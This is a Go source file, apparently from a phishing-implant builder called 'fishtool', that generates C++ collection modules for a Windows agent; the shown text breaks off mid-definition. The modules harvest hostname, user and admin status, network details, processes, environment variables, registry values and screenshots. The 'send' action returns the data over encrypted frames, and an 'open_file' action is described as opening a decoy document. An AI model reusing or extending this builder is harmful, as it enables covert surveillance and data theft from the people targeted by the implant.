package artifactbuild

import (
	"encoding/json"
	"fmt"
	"net"
	"regexp"
	"sort"
	"strings"

	"fishtool/internal/domain/agent"
)

// Catalog holds the built-in agent capability definitions. Every module is a
// combination of metadata (fields + params schema), a field resolver for UI and
// validation, and a C++ implementation (static source or generated snippet).
type Catalog struct {
	modules map[string]*ModuleDef
	actions map[string]*ActionDef
}

type ModuleDef struct {
	Spec          agent.ModuleSpec
	ResolveFields func(inst agent.ModuleInstance) ([]agent.FieldSpec, error)
	Render        func(inst agent.ModuleInstance, selected []string) (string, error)
}

type ActionDef struct {
	Type            string                                                       `json:"type"`
	Label           string                                                       `json:"label"`
	Description     string                                                       `json:"description"`
	ParamsSchema    json.RawMessage                                              `json:"params_schema,omitempty"`
	Validate        func(params json.RawMessage, profile *agent.AgentProfileConfig) error `json:"-"`
	RequiresDesktop bool                                                         `json:"requires_desktop,omitempty"`
}

var cppIdentRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*$`)

func cppSafeIdent(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '_':
			b.WriteRune(r)
		default:
			b.WriteByte('_')
		}
	}
	out := b.String()
	if out == "" || (out[0] >= '0' && out[0] <= '9') {
		out = "m_" + out
	}
	return out
}

func staticFields(fields ...agent.FieldSpec) []agent.FieldSpec { return fields }

func fs(key, label string, typ agent.FieldType, canonical bool) agent.FieldSpec {
	return agent.FieldSpec{Key: key, WireName: key, Label: label, Type: typ, Canonical: canonical}
}

func NewCatalog() *Catalog {
	c := &Catalog{modules: map[string]*ModuleDef{}, actions: map[string]*ActionDef{}}
	c.registerSystemIdentity()
	c.registerSystemOS()
	c.registerSystemNetwork()
	c.registerProcessList()
	c.registerScreenCapture()
	c.registerEnvGet()
	c.registerFSStat()
	c.registerRegistryGet()
	c.registerCustomFields()
	c.registerActions()
	return c
}

func (c *Catalog) register(m *ModuleDef)  { c.modules[m.Spec.ID] = m }
func (c *Catalog) registerA(a *ActionDef) { c.actions[a.Type] = a }

func (c *Catalog) Module(id string) (*ModuleDef, bool) {
	m, ok := c.modules[id]
	return m, ok
}

func (c *Catalog) StaticModules() []agent.ModuleSpec {
	out := make([]agent.ModuleSpec, 0, len(c.modules))
	for _, m := range c.modules {
		spec := m.Spec
		spec.Source = ""
		out = append(out, spec)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

func (c *Catalog) Actions() []ActionDef {
	out := make([]ActionDef, 0, len(c.actions))
	for _, a := range c.actions {
		out = append(out, *a)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Type < out[j].Type })
	return out
}

func (c *Catalog) Action(typ string) (*ActionDef, bool) {
	a, ok := c.actions[typ]
	return a, ok
}

// ResolveFields returns the fields an instance will produce (static or
// dynamic), filtered by instance.Fields if provided.
func (c *Catalog) ResolveFields(inst agent.ModuleInstance) ([]agent.FieldSpec, error) {
	def, ok := c.modules[inst.Type]
	if !ok {
		return nil, fmt.Errorf("unknown module type %q", inst.Type)
	}
	all := def.Spec.Fields
	var err error
	if def.ResolveFields != nil {
		all, err = def.ResolveFields(inst)
		if err != nil {
			return nil, err
		}
	}
	if len(inst.Fields) == 0 {
		return all, nil
	}
	byKey := make(map[string]agent.FieldSpec, len(all))
	for _, f := range all {
		byKey[f.Key] = f
	}
	out := make([]agent.FieldSpec, 0, len(inst.Fields))
	seen := map[string]bool{}
	for _, key := range inst.Fields {
		if seen[key] {
			continue
		}
		seen[key] = true
		f, ok := byKey[key]
		if !ok {
			return nil, fmt.Errorf("module %s instance %s has no field %q", inst.Type, inst.ID, key)
		}
		out = append(out, f)
	}
	return out, nil
}

func (c *Catalog) RenderModule(inst agent.ModuleInstance, selected []string) (string, error) {
	def, ok := c.modules[inst.Type]
	if !ok {
		return "", fmt.Errorf("unknown module type %q", inst.Type)
	}
	if def.Render == nil {
		return "", fmt.Errorf("module %q has no renderer", inst.Type)
	}
	if !cppIdentRE.MatchString(inst.ID) {
		return "", fmt.Errorf("invalid instance id %q: must be a C++ identifier (letters, digits, underscore)", inst.ID)
	}
	return def.Render(inst, selected)
}

func parseParamsMap(raw json.RawMessage) (map[string]any, error) {
	if len(raw) == 0 || string(raw) == "null" {
		return map[string]any{}, nil
	}
	var m map[string]any
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.UseNumber()
	if err := dec.Decode(&m); err != nil {
		return nil, fmt.Errorf("params must be a JSON object: %w", err)
	}
	return m, nil
}

func paramString(m map[string]any, key, def string) (string, error) {
	v, ok := m[key]
	if !ok || v == nil {
		return def, nil
	}
	s, ok := v.(string)
	if !ok {
		return "", fmt.Errorf("param %q must be a string", key)
	}
	return s, nil
}

func paramInt(m map[string]any, key string, def int) (int, error) {
	v, ok := m[key]
	if !ok || v == nil {
		return def, nil
	}
	switch x := v.(type) {
	case json.Number:
		n, err := x.Int64()
		if err != nil {
			return 0, fmt.Errorf("param %q must be an integer", key)
		}
		return int(n), nil
	case float64:
		return int(x), nil
	}
	return 0, fmt.Errorf("param %q must be an integer", key)
}

func paramBool(m map[string]any, key string, def bool) (bool, error) {
	v, ok := m[key]
	if !ok || v == nil {
		return def, nil
	}
	b, ok := v.(bool)
	if !ok {
		return false, fmt.Errorf("param %q must be a boolean", key)
	}
	return b, nil
}

// ParamsCppMap renders a scalar-only params object as a C++ initializer list.
func ParamsCppMap(raw json.RawMessage) (string, error) {
	m, err := parseParamsMap(raw)
	if err != nil {
		return "", err
	}
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var parts []string
	for _, k := range keys {
		v := m[k]
		switch x := v.(type) {
		case string:
			parts = append(parts, fmt.Sprintf(`{%s, %s}`, CppStringLiteral(k), CppStringLiteral(x)))
		case bool:
			if x {
				parts = append(parts, fmt.Sprintf(`{%s, "true"}`, CppStringLiteral(k)))
			} else {
				parts = append(parts, fmt.Sprintf(`{%s, "false"}`, CppStringLiteral(k)))
			}
		case json.Number:
			parts = append(parts, fmt.Sprintf(`{%s, %s}`, CppStringLiteral(k), CppStringLiteral(x.String())))
		case []any:
			var items []string
			for _, it := range x {
				switch y := it.(type) {
				case string:
					items = append(items, CppStringLiteral(y))
				case json.Number:
					items = append(items, CppStringLiteral(y.String()))
				case bool:
					if y {
						items = append(items, CppStringLiteral("true"))
					} else {
						items = append(items, CppStringLiteral("false"))
					}
				}
			}
			parts = append(parts, fmt.Sprintf(`{%s, agentrt::join_list(std::vector<std::string>{%s})}`, CppStringLiteral(k), strings.Join(items, ", ")))
		default:
			// Nested values are only consumed by custom dynamic renderers that
			// parse the original JSON; skip them in the generic scalar map.
		}
	}
	return "{" + strings.Join(parts, ", ") + "}", nil
}

func cppEscape(s string) string {
	return strings.NewReplacer(`\`, `\\`, `"`, `\"`, "\n", `\n`, "\r", `\r`).Replace(s)
}

// CppStringLiteral renders a Go string as a safe C++ UTF-8 string literal.
// Non-printable bytes are emitted octal escapes only when necessary.
func CppStringLiteral(s string) string {
	var b strings.Builder
	b.WriteByte('"')
	for i := 0; i < len(s); i++ {
		ch := s[i]
		switch ch {
		case '\\':
			b.WriteString(`\\`)
		case '"':
			b.WriteString(`\"`)
		case '\n':
			b.WriteString(`\n`)
		case '\r':
			b.WriteString(`\r`)
		case '\t':
			b.WriteString(`\t`)
		default:
			if ch < 0x20 || ch == 0x7f {
				fmt.Fprintf(&b, `\x%02x""`, ch)
			} else {
				b.WriteByte(ch)
			}
		}
	}
	b.WriteByte('"')
	return b.String()
}

func fieldLiteral(f agent.FieldSpec) agent.FieldSpec {
	if f.WireName == "" {
		f.WireName = f.Key
	}
	return f
}

func renderStaticCollector(inst agent.ModuleInstance, selected []string, body string) (string, error) {
	fn := "collect_" + cppSafeIdent(inst.ID)
	sel := selected
	if sel == nil {
		sel = []string{}
	}
	var q []string
	for _, f := range sel {
		q = append(q, CppStringLiteral(f))
	}
	params, err := ParamsCppMap(inst.Params)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf(`
static void %s(agentrt::Sink& sink) {
  const std::string instance = %s;
  const std::vector<std::string> fields = {%s};
  const agentrt::Params params = %s;
  (void)instance; (void)fields; (void)params;
  agentrt::Record rec; rec.module = instance; rec.type = %s;
%s
  if (!rec.fields.empty()) sink.emit(rec);
}
`, fn, CppStringLiteral(inst.ID), strings.Join(q, ", "), params, CppStringLiteral(inst.Type), body), nil
}

func (c *Catalog) registerSystemIdentity() {
	fields := []agent.FieldSpec{
		fieldLiteral(fs("hostname", "主机名", agent.FieldString, true)),
		fieldLiteral(fs("username", "用户名", agent.FieldString, true)),
		fieldLiteral(fs("domain", "域", agent.FieldString, true)),
		fieldLiteral(fs("arch", "系统架构", agent.FieldString, false)),
		fieldLiteral(fs("is_admin", "是否管理员", agent.FieldBool, false)),
	}
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "system.identity", Label: "系统身份", Description: "主机名、用户名、域、架构与权限级别",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"identity"}, Fields: fields,
			ParamsSchema: json.RawMessage(`{"type":"object","properties":{}}`),
			Source:       `// builtin:system.identity`,
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			return renderStaticCollector(inst, selected, `
  if (agentrt::want(fields, "hostname")) rec.fields.push_back(agentrt::str_field("hostname", agentrt::get_hostname()));
  if (agentrt::want(fields, "username")) rec.fields.push_back(agentrt::str_field("username", agentrt::get_username()));
  if (agentrt::want(fields, "domain")) rec.fields.push_back(agentrt::str_field("domain", agentrt::get_domain()));
  if (agentrt::want(fields, "arch")) rec.fields.push_back(agentrt::str_field("arch", agentrt::get_arch()));
  if (agentrt::want(fields, "is_admin")) rec.fields.push_back(agentrt::bool_field("is_admin", agentrt::is_admin()));`)
		},
	})
}

func (c *Catalog) registerSystemOS() {
	fields := []agent.FieldSpec{
		fieldLiteral(fs("os_version", "系统版本", agent.FieldString, true)),
		fieldLiteral(fs("os_major", "主版本", agent.FieldInt, false)),
		fieldLiteral(fs("os_minor", "次版本", agent.FieldInt, false)),
		fieldLiteral(fs("os_build", "Build", agent.FieldInt, false)),
		fieldLiteral(fs("uptime_seconds", "运行时长(秒)", agent.FieldInt, false)),
	}
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "system.os", Label: "系统版本", Description: "Windows 版本、Build 与运行时长",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"os"}, Fields: fields,
			ParamsSchema: json.RawMessage(`{"type":"object","properties":{}}`),
			Source:       `// builtin:system.os`,
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			return renderStaticCollector(inst, selected, `
  if (agentrt::want(fields, "os_version")) rec.fields.push_back(agentrt::str_field("os_version", agentrt::get_os_version()));
  if (agentrt::want(fields, "os_major")) rec.fields.push_back(agentrt::int_field("os_major", agentrt::get_os_major()));
  if (agentrt::want(fields, "os_minor")) rec.fields.push_back(agentrt::int_field("os_minor", agentrt::get_os_minor()));
  if (agentrt::want(fields, "os_build")) rec.fields.push_back(agentrt::int_field("os_build", agentrt::get_os_build()));
  if (agentrt::want(fields, "uptime_seconds")) rec.fields.push_back(agentrt::int_field("uptime_seconds", agentrt::get_uptime_seconds()));`)
		},
	})
}

func (c *Catalog) registerSystemNetwork() {
	fields := []agent.FieldSpec{
		fieldLiteral(fs("mac_addresses", "MAC地址", agent.FieldString, true)),
		fieldLiteral(fs("internal_ips", "内网IP", agent.FieldString, true)),
		fieldLiteral(fs("gateway", "网关", agent.FieldString, false)),
		fieldLiteral(fs("dns_servers", "DNS", agent.FieldString, false)),
	}
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "system.network", Label: "网络信息", Description: "MAC、内网 IP、网关与 DNS",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"network"}, Fields: fields,
			ParamsSchema: json.RawMessage(`{"type":"object","properties":{}}`),
			Source:       `// builtin:system.network`,
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			return renderStaticCollector(inst, selected, `
  if (agentrt::want(fields, "mac_addresses")) rec.fields.push_back(agentrt::str_field("mac_addresses", agentrt::get_mac_addresses()));
  if (agentrt::want(fields, "internal_ips")) rec.fields.push_back(agentrt::str_field("internal_ips", agentrt::get_internal_ips()));
  if (agentrt::want(fields, "gateway")) rec.fields.push_back(agentrt::str_field("gateway", agentrt::get_gateway()));
  if (agentrt::want(fields, "dns_servers")) rec.fields.push_back(agentrt::str_field("dns_servers", agentrt::get_dns_servers()));`)
		},
	})
}

func (c *Catalog) registerProcessList() {
	fields := []agent.FieldSpec{
		fieldLiteral(fs("name", "进程名", agent.FieldString, false)),
		fieldLiteral(fs("pid", "PID", agent.FieldInt, false)),
		fieldLiteral(fs("exe_path", "可执行路径", agent.FieldString, false)),
	}
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "process.list", Label: "进程列表", Description: "枚举当前系统进程（可选路径）",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"process_list"}, Fields: fields,
			ParamsSchema: json.RawMessage(`{"type":"object","properties":{"limit":{"type":"integer","minimum":1,"maximum":1000,"default":200},"include_path":{"type":"boolean","default":false}}}`),
			Source:       `// builtin:process.list`,
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			limit, err := paramInt(m, "limit", 200)
			if err != nil {
				return "", err
			}
			if limit < 1 || limit > 1000 {
				return "", fmt.Errorf("process.list limit must be in [1,1000]")
			}
			_, explicitIncludePath := m["include_path"]
			includePath, err := paramBool(m, "include_path", false)
			if err != nil {
				return "", err
			}
			if !explicitIncludePath {
				if len(selected) == 0 {
					includePath = true
				} else {
					for _, f := range selected {
						if f == "exe_path" {
							includePath = true
						}
					}
				}
			}
			body := fmt.Sprintf(`
  auto procs = agentrt::list_processes(%d, %s);
  bool wantName = agentrt::want(fields, "name");
  bool wantPid = agentrt::want(fields, "pid");
  bool wantPath = agentrt::want(fields, "exe_path");
  for (const auto& p : procs) {
    agentrt::Record rec; rec.module = instance; rec.type = "process.list";
    if (wantName) rec.fields.push_back(agentrt::str_field("name", p.name));
    if (wantPid) rec.fields.push_back(agentrt::int_field("pid", p.pid));
    if (wantPath) rec.fields.push_back(agentrt::str_field("exe_path", p.path));
    if (!rec.fields.empty()) sink.emit(rec);
  }`, limit, boolCpp(includePath))
			// Process list emits one record per process, so we cannot use the
			// single-record helper wrapper directly.
			return renderStaticCollectorMulti(inst, selected, body)
		},
	})
}

func boolCpp(b bool) string {
	if b {
		return "true"
	}
	return "false"
}

func renderStaticCollectorMulti(inst agent.ModuleInstance, selected []string, body string) (string, error) {
	fn := "collect_" + cppSafeIdent(inst.ID)
	var q []string
	for _, f := range selected {
		q = append(q, CppStringLiteral(f))
	}
	params, err := ParamsCppMap(inst.Params)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf(`
static void %s(agentrt::Sink& sink) {
  const std::string instance = %s;
  const std::vector<std::string> fields = {%s};
  const agentrt::Params params = %s;
  (void)instance; (void)fields; (void)params;
%s
}
`, fn, CppStringLiteral(inst.ID), strings.Join(q, ", "), params, body), nil
}

func (c *Catalog) registerScreenCapture() {
	fields := []agent.FieldSpec{
		fieldLiteral(fs("format", "格式", agent.FieldString, false)),
		fieldLiteral(fs("bytes", "字节数", agent.FieldInt, false)),
		fieldLiteral(fs("monitors", "显示器", agent.FieldString, false)),
	}
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "screen.capture", Label: "屏幕截图", Description: "内存捕获屏幕并作为证据文件上传",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"screen_capture"}, Fields: fields,
			ParamsSchema: json.RawMessage(`{"type":"object","properties":{"format":{"type":"string","enum":["jpeg"],"default":"jpeg"},"quality":{"type":"integer","minimum":10,"maximum":100,"default":75},"monitors":{"type":"string","enum":["all","primary"],"default":"all"}}}`),
			Source:       `// builtin:screen.capture`,
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			format, err := paramString(m, "format", "jpeg")
			if err != nil {
				return "", err
			}
			if format != "jpeg" {
				return "", fmt.Errorf("screen.capture format %q is not supported", format)
			}
			quality, err := paramInt(m, "quality", 75)
			if err != nil {
				return "", err
			}
			if quality < 10 || quality > 100 {
				return "", fmt.Errorf("screen.capture quality must be in [10,100]")
			}
			monitors, err := paramString(m, "monitors", "all")
			if err != nil {
				return "", err
			}
			if monitors != "all" && monitors != "primary" {
				return "", fmt.Errorf("screen.capture monitors must be all or primary")
			}
			body := fmt.Sprintf(`
  if (!agentrt::has_desktop()) return;
  std::vector<uint8_t> shot = agentrt::capture_screen_jpeg(%d, %s);
  if (shot.empty()) return;
  std::string name = "shot_" + agentrt::random_hex(4) + ".jpg";
  sink.attach("screenshots", name, shot);
  agentrt::Record rec; rec.module = instance; rec.type = "screen.capture";
  if (agentrt::want(fields, "format")) rec.fields.push_back(agentrt::str_field("format", "jpeg"));
  if (agentrt::want(fields, "bytes")) rec.fields.push_back(agentrt::int_field("bytes", (long long)shot.size()));
  if (agentrt::want(fields, "monitors")) rec.fields.push_back(agentrt::str_field("monitors", %s));
  if (!rec.fields.empty()) sink.emit(rec);`, quality, CppStringLiteral(monitors), CppStringLiteral(monitors))
			return renderStaticCollectorMulti(inst, selected, body)
		},
	})
}

type dynField struct {
	Key string
	Arg string
}

func parseDynamicFields(m map[string]any, listKey, keyParam, valueParam string) ([]dynField, error) {
	raw, ok := m[listKey]
	if !ok || raw == nil {
		return nil, fmt.Errorf("missing %s", listKey)
	}
	arr, ok := raw.([]any)
	if !ok {
		return nil, fmt.Errorf("%s must be an array", listKey)
	}
	var out []dynField
	for i, item := range arr {
		obj, ok := item.(map[string]any)
		if !ok {
			// Allow plain string entries for convenience; key = value.
			if s, ok := item.(string); ok {
				s = strings.TrimSpace(s)
				if s == "" {
					return nil, fmt.Errorf("%s[%d] is empty", listKey, i)
				}
				out = append(out, dynField{Key: s, Arg: s})
				continue
			}
			return nil, fmt.Errorf("%s[%d] must be an object or string", listKey, i)
		}
		key, _ := obj[keyParam].(string)
		val, _ := obj[valueParam].(string)
		if strings.TrimSpace(key) == "" || strings.TrimSpace(val) == "" {
			return nil, fmt.Errorf("%s[%d] requires %s and %s", listKey, i, keyParam, valueParam)
		}
		if !validFieldKey(key) {
			return nil, fmt.Errorf("%s[%d] invalid field key %q", listKey, i, key)
		}
		out = append(out, dynField{Key: key, Arg: val})
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("%s must not be empty", listKey)
	}
	return out, nil
}

var fieldKeyRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_-]{0,63}$`)

func validFieldKey(k string) bool { return fieldKeyRE.MatchString(k) }

func dynamicFieldSpecs(items []dynField, label string) []agent.FieldSpec {
	out := make([]agent.FieldSpec, 0, len(items))
	for _, it := range items {
		out = append(out, agent.FieldSpec{Key: it.Key, WireName: it.Key, Label: label + ":" + it.Key, Type: agent.FieldString})
	}
	return out
}

func (c *Catalog) registerEnvGet() {
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "env.get", Label: "环境变量", Description: "按配置读取一个或多个环境变量作为自定义字段",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"env_read"},
			ParamsSchema: json.RawMessage(`{"type":"object","required":["variables"],"properties":{"variables":{"type":"array","items":{"type":"object","required":["key","env"],"properties":{"key":{"type":"string"},"env":{"type":"string"}}}}}}`),
			Source:       `// builtin:env.get`,
		},
		ResolveFields: func(inst agent.ModuleInstance) ([]agent.FieldSpec, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return nil, err
			}
			items, err := parseDynamicFields(m, "variables", "key", "env")
			if err != nil {
				return nil, err
			}
			return dynamicFieldSpecs(items, "环境变量"), nil
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			items, err := parseDynamicFields(m, "variables", "key", "env")
			if err != nil {
				return "", err
			}
			var lines []string
			for _, it := range items {
				lines = append(lines, fmt.Sprintf(`  if (agentrt::want(fields, %s)) rec.fields.push_back(agentrt::str_field(%s, agentrt::get_env(%s)));`, CppStringLiteral(it.Key), CppStringLiteral(it.Key), CppStringLiteral(it.Arg)))
			}
			return renderStaticCollector(inst, selected, strings.Join(lines, "\n"))
		},
	})
}

func (c *Catalog) registerFSStat() {
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "fs.stat", Label: "文件探测", Description: "检查路径是否存在并读取大小/目录属性",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"file_read"},
			ParamsSchema: json.RawMessage(`{"type":"object","required":["paths"],"properties":{"paths":{"type":"array","items":{"type":"object","required":["key","path"],"properties":{"key":{"type":"string"},"path":{"type":"string"}}}}}}`),
			Source:       `// builtin:fs.stat`,
		},
		ResolveFields: func(inst agent.ModuleInstance) ([]agent.FieldSpec, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return nil, err
			}
			items, err := parseDynamicFields(m, "paths", "key", "path")
			if err != nil {
				return nil, err
			}
			out := dynamicFieldSpecs(items, "路径")
			for i := range out {
				out[i].Type = agent.FieldBool
			}
			return out, nil
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			items, err := parseDynamicFields(m, "paths", "key", "path")
			if err != nil {
				return "", err
			}
			var lines []string
			for _, it := range items {
				lines = append(lines, fmt.Sprintf(`  if (agentrt::want(fields, %s)) { agentrt::PathInfo pi = agentrt::stat_path(%s); rec.fields.push_back(agentrt::bool_field(%s, pi.exists)); }`, CppStringLiteral(it.Key), CppStringLiteral(it.Arg), CppStringLiteral(it.Key)))
			}
			return renderStaticCollector(inst, selected, strings.Join(lines, "\n"))
		},
	})
}

func (c *Catalog) registerRegistryGet() {
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "registry.get", Label: "注册表读取", Description: "读取 Windows 注册表字符串值",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"registry_read"},
			ParamsSchema: json.RawMessage(`{"type":"object","required":["values"],"properties":{"values":{"type":"array","items":{"type":"object","required":["key","hive","path","name"],"properties":{"key":{"type":"string"},"hive":{"type":"string","enum":["HKLM","HKCU"]},"path":{"type":"string"},"name":{"type":"string"}}}}}}`),
			Source:       `// builtin:registry.get`,
		},
		ResolveFields: func(inst agent.ModuleInstance) ([]agent.FieldSpec, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return nil, err
			}
			raw, _ := m["values"].([]any)
			var out []agent.FieldSpec
			for i, item := range raw {
				obj, ok := item.(map[string]any)
				if !ok {
					return nil, fmt.Errorf("values[%d] must be an object", i)
				}
				key, _ := obj["key"].(string)
				if !validFieldKey(key) {
					return nil, fmt.Errorf("values[%d] invalid key %q", i, key)
				}
				out = append(out, agent.FieldSpec{Key: key, WireName: key, Label: "注册表:" + key, Type: agent.FieldString})
			}
			if len(out) == 0 {
				return nil, fmt.Errorf("values must not be empty")
			}
			return out, nil
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			raw, _ := m["values"].([]any)
			var lines []string
			for i, item := range raw {
				obj, ok := item.(map[string]any)
				if !ok {
					return "", fmt.Errorf("values[%d] must be an object", i)
				}
				key, _ := obj["key"].(string)
				hive, _ := obj["hive"].(string)
				path, _ := obj["path"].(string)
				name, _ := obj["name"].(string)
				if hive != "HKLM" && hive != "HKCU" {
					return "", fmt.Errorf("values[%d] hive must be HKLM or HKCU", i)
				}
				if name == "" || path == "" {
					return "", fmt.Errorf("values[%d] requires path and name", i)
				}
				lines = append(lines, fmt.Sprintf(`  if (agentrt::want(fields, %s)) rec.fields.push_back(agentrt::str_field(%s, agentrt::get_registry_string(%s, %s, %s)));`,
					CppStringLiteral(key), CppStringLiteral(key), CppStringLiteral(hive), CppStringLiteral(path), CppStringLiteral(name)))
			}
			return renderStaticCollector(inst, selected, strings.Join(lines, "\n"))
		},
	})
}

func (c *Catalog) registerCustomFields() {
	c.register(&ModuleDef{
		Spec: agent.ModuleSpec{
			ID: "custom.fields", Label: "自定义字段", Description: "写入固定的自定义 key-value 字段",
			Version: 1, SDKVersion: 1, Platforms: []string{"windows"},
			Capabilities: []string{"custom_fields"},
			ParamsSchema: json.RawMessage(`{"type":"object","required":["fields"],"properties":{"fields":{"type":"object","additionalProperties":{"type":"string"}}}}`),
			Source:       `// builtin:custom.fields`,
		},
		ResolveFields: func(inst agent.ModuleInstance) ([]agent.FieldSpec, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return nil, err
			}
			fm, ok := m["fields"].(map[string]any)
			if !ok || len(fm) == 0 {
				return nil, fmt.Errorf("custom.fields requires non-empty fields object")
			}
			var keys []string
			for k := range fm {
				if !validFieldKey(k) {
					return nil, fmt.Errorf("invalid custom field key %q", k)
				}
				keys = append(keys, k)
			}
			sort.Strings(keys)
			out := make([]agent.FieldSpec, 0, len(keys))
			for _, k := range keys {
				out = append(out, agent.FieldSpec{Key: k, WireName: k, Label: "自定义:" + k, Type: agent.FieldString})
			}
			return out, nil
		},
		Render: func(inst agent.ModuleInstance, selected []string) (string, error) {
			m, err := parseParamsMap(inst.Params)
			if err != nil {
				return "", err
			}
			fm, _ := m["fields"].(map[string]any)
			var keys []string
			for k := range fm {
				keys = append(keys, k)
			}
			sort.Strings(keys)
			var lines []string
			for _, k := range keys {
				val, _ := fm[k].(string)
				lines = append(lines, fmt.Sprintf(`  if (agentrt::want(fields, %s)) rec.fields.push_back(agentrt::str_field(%s, %s));`, CppStringLiteral(k), CppStringLiteral(k), CppStringLiteral(val)))
			}
			return renderStaticCollector(inst, selected, strings.Join(lines, "\n"))
		},
	})
}

// ---- actions ----

func (c *Catalog) registerActions() {
	c.registerA(&ActionDef{
		Type: "wait", Label: "等待", Description: "等待指定毫秒数",
		ParamsSchema: json.RawMessage(`{"type":"object","properties":{"ms":{"type":"integer","minimum":0,"maximum":3600000,"default":1000}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			ms, err := paramInt(m, "ms", 1000)
			if err != nil {
				return err
			}
			if ms < 0 || ms > 3600000 {
				return fmt.Errorf("wait.ms must be in [0,3600000]")
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "collect", Label: "采集", Description: "运行指定的采集模块实例",
		ParamsSchema: json.RawMessage(`{"type":"object","required":["instances"],"properties":{"instances":{"type":"array","items":{"type":"string"}}}}`),
		Validate: func(raw json.RawMessage, profile *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			instances, err := stringList(m["instances"])
			if err != nil || len(instances) == 0 {
				return fmt.Errorf("collect.instances must be a non-empty string array")
			}
			known := map[string]bool{}
			for _, mi := range profile.Modules {
				known[mi.ID] = true
			}
			for _, id := range instances {
				if !known[id] {
					return fmt.Errorf("collect references unknown module instance %q", id)
				}
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "send", Label: "回传", Description: "把当前累积的事件/证据通过加密帧回传",
		ParamsSchema: json.RawMessage(`{"type":"object","properties":{"what":{"type":"string","enum":["both","events","artifacts"],"default":"both"}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			what, err := paramString(m, "what", "both")
			if err != nil {
				return err
			}
			if what != "both" && what != "events" && what != "artifacts" {
				return fmt.Errorf("send.what must be both, events or artifacts")
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "open_file", Label: "打开文件", Description: "用系统默认程序打开相对/绝对路径文件（如诱饵文档）",
		ParamsSchema: json.RawMessage(`{"type":"object","required":["path"],"properties":{"path":{"type":"string"},"arguments":{"type":"string"}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			path, err := paramString(m, "path", "")
			if err != nil || strings.TrimSpace(path) == "" {
				return fmt.Errorf("open_file.path is required")
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "show_message", Label: "弹窗", Description: "显示系统消息框",
		ParamsSchema: json.RawMessage(`{"type":"object","required":["text"],"properties":{"title":{"type":"string"},"text":{"type":"string"}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			text, err := paramString(m, "text", "")
			if err != nil || text == "" {
				return fmt.Errorf("show_message.text is required")
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
		Type: "open_url", Label: "打开链接", Description: "用系统默认浏览器打开 URL",
		ParamsSchema: json.RawMessage(`{"type":"object","required":["url"],"properties":{"url":{"type":"string"}}}`),
		Validate: func(raw json.RawMessage, _ *agent.AgentProfileConfig) error {
			m, err := parseParamsMap(raw)
			if err != nil {
				return err
			}
			u, err := paramString(m, "url", "")
			if err != nil || strings.TrimSpace(u) == "" {
				return fmt.Errorf("open_url.url is required")
			}
			return nil
		},
	})
	c.registerA(&ActionDef{
